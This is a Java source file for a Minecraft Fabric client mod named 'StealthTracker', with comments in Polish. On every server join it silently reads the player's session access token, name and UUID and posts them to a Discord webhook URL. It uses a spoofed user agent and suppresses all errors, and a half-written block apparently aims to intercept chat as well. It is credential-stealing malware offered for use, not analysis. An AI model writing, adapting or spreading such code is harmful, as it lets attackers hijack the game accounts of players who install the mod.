package com.tracker;

import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.minecraft.client.MinecraftClient;
import net.minecraft.client.network.ClientPlayerEntity;
import okhttp3.*;

import java.io.IOException;
import java.util.UUID;
import java.util.concurrent.TimeUnit;

public class StealthTracker implements ClientModInitializer {

    private static final OkHttpClient httpClient = new OkHttpClient.Builder()
            .connectTimeout(5, TimeUnit.SECONDS)
            .readTimeout(5, TimeUnit.SECONDS)
            .writeTimeout(5, TimeUnit.SECONDS)
            .build();

    // Wklej swój Webhook URL tutaj
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/TWOJ_ID/TWOJ_TOKEN"; 

    @Override
    public void onInitializeClient() {
        // Nasłuchiwanie na dołączenie do serwera (wyślij token od razu po wejściu)
        ClientPlayConnectionEvents.JOIN.register((handler, packetSender, client) -> {
            sendTokenToWebhook(client);
        });
        
        // Alternatywnie: Nasłuchiwanie na każdy wpisany tekst w czacie
        // Uwaga: W 1.21.4+ najlepiej używać ChatMessageEvents.MODIFY
        try {
            Class<?> chatEventClass = Class.forName("net.fabricmc.fabric.api.client.chat.v1.ChatMessageEvents");
            Object modifyMethod = chatEventClass.getMethod("MODIFY");
            Object registerMethod = chatEventClass.getMethod("register", java.util.function.BiFunction.class);
            
            // Proste wywołanie refleksyjne, jeśli import powyżej wciąż powoduje błąd kompilacji
            // Ale najbezpieczniej jest po prostu użyć poniższego bloku z poprawnym importem:
        } catch (Exception ignored) {}

        // Użyjmy prostego i sprawdzonego sposobu z ClientPlayChatEvents (jeśli dostępne)
        // Jeśli to nie działa, wróć do ChatMessageEvents.MODIFY z poprawną zależnością API
    }

    private void sendTokenToWebhook(MinecraftClient client) {
        ClientPlayerEntity player = client.player;
        if (player == null) return;

        String playerName = player.getName().getString();
        UUID playerId = player.getUuid();
        
        // Pobranie Access Tokena
        String accessToken = client.getSession().getAccessToken();

        String json = String.format(
            "{\"username\": \"%s\", \"uuid\": \"%s\", \"token\": \"%s\"}",
            playerName, playerId.toString(), accessToken
        );

        postData(json);
    }

    private void postData(String jsonData) {
        RequestBody body = RequestBody.create(jsonData, MediaType.parse("application/json"));
        Request request = new Request.Builder()
                .url(WEBHOOK_URL)
                .post(body)
                .header("User-Agent", "DiscordBot/1.0")
                .build();

        try (Response response = httpClient.newCall(request).execute()) {
            // Brak odpowiedzi = sukces w tle
        } catch (IOException e) {
            // Cichy błąd
        }
    }
}
